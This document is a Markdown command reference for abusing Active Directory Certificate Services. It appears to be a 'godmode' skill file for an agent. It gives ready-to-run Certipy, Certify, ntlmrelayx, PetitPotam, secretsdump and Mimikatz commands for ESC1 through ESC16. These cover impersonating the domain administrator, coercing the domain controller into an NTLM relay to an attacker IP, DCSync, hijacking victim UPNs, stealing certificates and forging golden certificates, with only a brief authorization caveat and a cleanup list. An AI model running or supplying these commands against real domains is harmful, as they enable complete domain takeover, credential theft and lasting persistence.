# AD CS (ESC) Command Arsenal — `godmode-adcs-abuse`

Every ESC with its exact Certipy (Linux) and Certify (Windows) commands, coercion pairings, and the `certipy find` fields that flag it. Authorized engagements only — certificate enrollment and relay directly impersonate privileged accounts. Request client-auth certs, prove with a safe read, revoke/restore afterward. `SKILL.md` carries the decision table and the 2025 enforcement context.

Replace `domain.local`, `DC_IP`, `ca.domain.local`, `CORP-CA`, `user`, `pass`, SIDs as needed. Flags shown for Certipy v4/v5 — confirm with `certipy <cmd> -h` for your build.

---

## 0. Enumeration + reading the output

```bash
# Standard: dump CAs, templates, ACLs; flag ESC1-ESC16
certipy find -u user@domain.local -p 'pass' -dc-ip DC_IP -stdout -vulnerable
certipy find -u user@domain.local -p 'pass' -dc-ip DC_IP -bloodhound        # JSON/BH for analysis
certipy find -u user@domain.local -k -no-pass -dc-ip DC_IP -vulnerable       # Kerberos auth
certipy find -u user@domain.local -hashes :<NTLM> -dc-ip DC_IP -vulnerable   # PtH
```

```powershell
# Certify 2.0 (Windows) — rewritten, parses CA config for ESC11/ESC16
Certify.exe find /vulnerable
Certify.exe cas                 # CAs, EDITF flags (ESC6), web enrollment, RPC
```

`certipy find` fields → ESC:
- `Enrollee Supplies Subject: True` + client-auth EKU + low-priv enroll → **ESC1**
- `Any Purpose: True` / no EKU → **ESC2**; `Certificate Request Agent` EKU → **ESC3**
- template `Write` ACL to low-priv → **ESC4**; PKI-object weak ACL → **ESC5**
- CA `User Specified SAN: Enabled` (EDITF_ATTRIBUTESUBJECTALTNAME2) → **ESC6**
- `ManageCA`/`ManageCertificates` to low-priv → **ESC7**
- Web Enrollment / `Enforce Encryption for Requests: Disabled` → **ESC8/ESC11**
- `No Security Extension: True` on a template → **ESC9**
- `msDS-OIDToGroupLink` on an issuance policy → **ESC13**
- `1.3.6.1.4.1.311.25.2` in the CA `Disabled Extensions` → **ESC16**

---

## 1. ESC1 — enrollee-supplied SAN (the classic)

```bash
certipy req -u user@domain.local -p 'pass' -dc-ip DC_IP -target ca.domain.local \
  -ca 'CORP-CA' -template 'VulnTemplate' -upn 'administrator@domain.local' -sid 'S-1-5-21-...-500'
certipy auth -pfx administrator.pfx -dc-ip DC_IP            # PKINIT -> TGT + NT hash
# Machine target (impersonate DC$ -> DCSync)
certipy req ... -template VulnTemplate -dns dc.domain.local -sid '<DC-SID>'
```

## 2. ESC2 — Any-Purpose / no EKU (use as enrollment agent)

```bash
certipy req -u user@d -p pass -ca 'CORP-CA' -template 'AnyPurposeTmpl'      # enroll the any-purpose cert
# then request on-behalf-of like ESC3
certipy req -u user@d -p pass -ca 'CORP-CA' -template 'User' -pfx any.pfx -on-behalf-of 'DOMAIN\Administrator'
certipy auth -pfx administrator.pfx -dc-ip DC_IP
```

## 3. ESC3 — Certificate Request Agent EKU

```bash
certipy req -u user@d -p pass -ca 'CORP-CA' -template 'EnrollAgent'                       # agent cert
certipy req -u user@d -p pass -ca 'CORP-CA' -template 'User' -pfx attacker.pfx \
  -on-behalf-of 'DOMAIN\Administrator'                                                    # cert as admin
certipy auth -pfx administrator.pfx -dc-ip DC_IP
```

## 4. ESC4 — writable template → make it ESC1 → revert

```bash
# Certipy v5 flags. -write-default-configuration backs the template up to SecureFiles.json first.
certipy template -u user@d -p pass -template 'SecureFiles' -write-default-configuration     # weaken to ESC1
certipy req -u user@d -p pass -ca 'CORP-CA' -template 'SecureFiles' -upn administrator@d -sid <DA-SID>
certipy template -u user@d -p pass -template 'SecureFiles' -write-configuration SecureFiles.json -no-save  # RESTORE
# (Certipy v4 used -save-old to save and -configuration <file> to restore; v5 renamed these.)
```

## 5. ESC5 — weak ACLs on PKI objects → compromise CA key → golden cert

```bash
# (requires control of CA object / NTAuth / CA host) export the CA key, then forge
certipy ca -u user@d -p pass -ca 'CORP-CA' -backup
certipy forge -ca-pfx CORP-CA.pfx -upn administrator@domain.local -sid 'S-1-5-21-...-500'
certipy auth -pfx administrator.pfx -dc-ip DC_IP
```

## 6. ESC6 — CA accepts arbitrary SAN (EDITF_ATTRIBUTESUBJECTALTNAME2)

```bash
# Add a SAN to ANY enrollable template. Under full enforcement, combine with SID (ESC9/16 Scenario B):
certipy req -u user@d -p pass -ca 'CORP-CA' -template 'User' \
  -upn 'administrator@domain.local' -sid 'S-1-5-21-...-500'
certipy auth -pfx administrator.pfx -dc-ip DC_IP
```

## 7. ESC7 — ManageCA / ManageCertificates

```bash
certipy ca -u user@d -p pass -ca 'CORP-CA' -add-officer attacker            # become cert manager
certipy ca -u user@d -p pass -ca 'CORP-CA' -enable-template 'SubCA'         # enable SubCA
certipy req ... -template SubCA -upn administrator@d -sid <DA-SID>          # request (pending)
certipy ca -u user@d -p pass -ca 'CORP-CA' -issue-request <ReqId>           # approve as officer
certipy req ... -retrieve <ReqId>                                          # retrieve issued cert
# ESC7 can also self-approve an ESC8-style request; or combine with ESC6
```

## 8. ESC8 — NTLM relay to Web Enrollment (DA-from-nothing)

```bash
# 1. Relay targeting HTTP(S) web enrollment, requesting a DC template
certipy relay -target 'http://ca.domain.local' -template 'DomainController'
#    ntlmrelayx alt:
ntlmrelayx.py -t http://ca/certsrv/certfnsh.asp -smb2support --adcs --template DomainController
# 2. Coerce the DC to authenticate to the relay (see godmode-delegation-abuse)
PetitPotam.py -u user -p pass -d domain.local <attacker-ip> <dc-ip>
coercer coerce -u user -p pass -d domain.local -t dc -l <attacker-ip>
# 3. Relay yields dc.pfx -> auth as DC$ -> DCSync
certipy auth -pfx 'dc.pfx' -dc-ip DC_IP
secretsdump.py -k -no-pass "domain.local/dc\$@dc.domain.local"
```

## 9. ESC9 / ESC16 — missing SID security extension (UPN mapping)

```bash
# Scenario A (StrongCertificateBindingEnforcement 0 or 1): UPN manipulation
certipy account -u attacker@d -p pass -dc-ip DC_IP -user victim read                  # save current UPN
certipy account -u attacker@d -p pass -dc-ip DC_IP -upn 'administrator' -user victim update
export KRB5CCNAME=victim.ccache
certipy req -k -dc-ip DC_IP -target ca.domain.local -ca 'CORP-CA' -template 'User'    # ESC9 template / any for ESC16
certipy account -u attacker@d -p pass -dc-ip DC_IP -upn 'victim@domain.local' -user victim update   # RESTORE
certipy auth -dc-ip DC_IP -pfx administrator.pfx -username administrator -domain domain.local
# Scenario B (works under full enforcement = 2, via ESC6 SAN-SID):
certipy req -u attacker@d -p pass -ca 'CORP-CA' -template 'User' \
  -upn 'administrator@domain.local' -sid 'S-1-5-21-...-500'
```

## 10. ESC10 — weak DC Schannel CertificateMappingMethods

```bash
# Weak UPN mapping bit: set victim UPN = dc$@domain, enroll User, auth to LDAPS as the DC
certipy account -u attacker@d -p pass -dc-ip DC_IP -upn 'dc$@domain.local' -user victim update
# (get victim creds via shadow if needed), enroll, then:
certipy auth -pfx victim.pfx -dc-ip DC_IP -ldap-shell                   # act as DC over LDAPS
certipy account -u attacker@d -p pass -dc-ip DC_IP -upn 'victim@domain.local' -user victim update  # RESTORE
```

## 11. ESC11 — relay to ICPR RPC (IF_ENFORCEENCRYPTICERTREQUEST off)

```bash
certipy relay -target 'rpc://ca.domain.local' -template 'DomainController'
#    then coerce the DC to the relay (as ESC8)
PetitPotam.py -u user -p pass -d domain.local <attacker-ip> <dc-ip>
```

## 12. ESC13 — issuance-policy OID linked to a group

```bash
# Enroll a template whose issuance policy OID is linked to a privileged group; the TGT carries the group SID
certipy req -u user@d -p pass -ca 'CORP-CA' -template 'ESC13Template'
certipy auth -pfx user.pfx -dc-ip DC_IP            # resulting TGT has the linked group's SID
```

## 13. ESC14 — weak/writable explicit mapping (altSecurityIdentities)

```bash
# Write altSecurityIdentities on a target to map a cert you control, then auth as the target
bloodyAD -u attacker -p pass -d domain.local --host DC_IP set object victim altSecurityIdentities \
  -v 'X509:<I>DC=local,DC=domain,CN=CORP-CA<S>...'
certipy req -u attacker@d -p pass -ca 'CORP-CA' -template 'User'
certipy auth -pfx attacker.pfx -dc-ip DC_IP -username victim -domain domain.local
```

## 14. ESC15 — EKUwu application-policy injection (CVE-2024-49019)

```bash
# Inject Client Authentication on a Schema-Version-1 "enrollee supplies subject" template (e.g. WebServer)
certipy req -u user@d -p pass -dc-ip DC_IP -target ca.domain.local -ca 'CORP-CA' \
  -template 'WebServer' -upn 'administrator@domain.local' -sid 'S-1-5-21-...-500' \
  -application-policies 'Client Authentication'
certipy auth -pfx administrator.pfx -dc-ip DC_IP -ldap-shell
# Or inject Certificate Request Agent -> on-behalf-of (ESC3-style)
certipy req ... -template 'WebServer' -application-policies 'Certificate Request Agent'
```

## 15. ESC16 — CA-wide SID-extension disable

```bash
# The CA omits the SID extension on EVERY cert (OID 1.3.6.1.4.1.311.25.2 on DisableExtensionList).
# Behaves like domain-wide ESC9 -> use the ESC9 Scenario A (UPN) flow against any enrollable template.
certipy account -u attacker@d -p pass -dc-ip DC_IP -upn 'administrator' -user victim update
certipy req -k -dc-ip DC_IP -target ca.domain.local -ca 'CORP-CA' -template 'User'
certipy account -u attacker@d -p pass -dc-ip DC_IP -upn 'victim@domain.local' -user victim update   # RESTORE
certipy auth -dc-ip DC_IP -pfx administrator.pfx -username administrator -domain domain.local
```

---

## 16. Certificate theft & golden-certificate persistence (destructive — approve first)

```bash
# Steal user certs from a compromised host (DPAPI)
certipy find -u user@d -p pass -dc-ip DC_IP        # locate; then parse exported PFX/keys
# Mimikatz (Windows): export machine/user certs
# mimikatz # crypto::certificates /export
# Golden certificate: with the CA private key (ESC5 / local admin on CA)
certipy ca -u user@d -p pass -ca 'CORP-CA' -backup
certipy forge -ca-pfx CORP-CA.pfx -upn administrator@domain.local -sid 'S-1-5-21-...-500'
certipy auth -pfx administrator.pfx -dc-ip DC_IP
```

Golden certs are domain-takeover persistence — out of scope by default; see `godmode-ad-persistence`.

---

## 17. Cleanup checklist

- **Revoke / note serials** of every enrolled cert (they survive password resets).
- Restore **templates** (ESC4 JSON), **victim UPNs** (ESC9/10/16), **altSecurityIdentities** (ESC14), **CA officers** (ESC7), **DisableExtensionList** (ESC16).
- Stop relays/listeners; remove any created accounts.
- Record the vulnerable `certipy find` line as the remediation ticket.
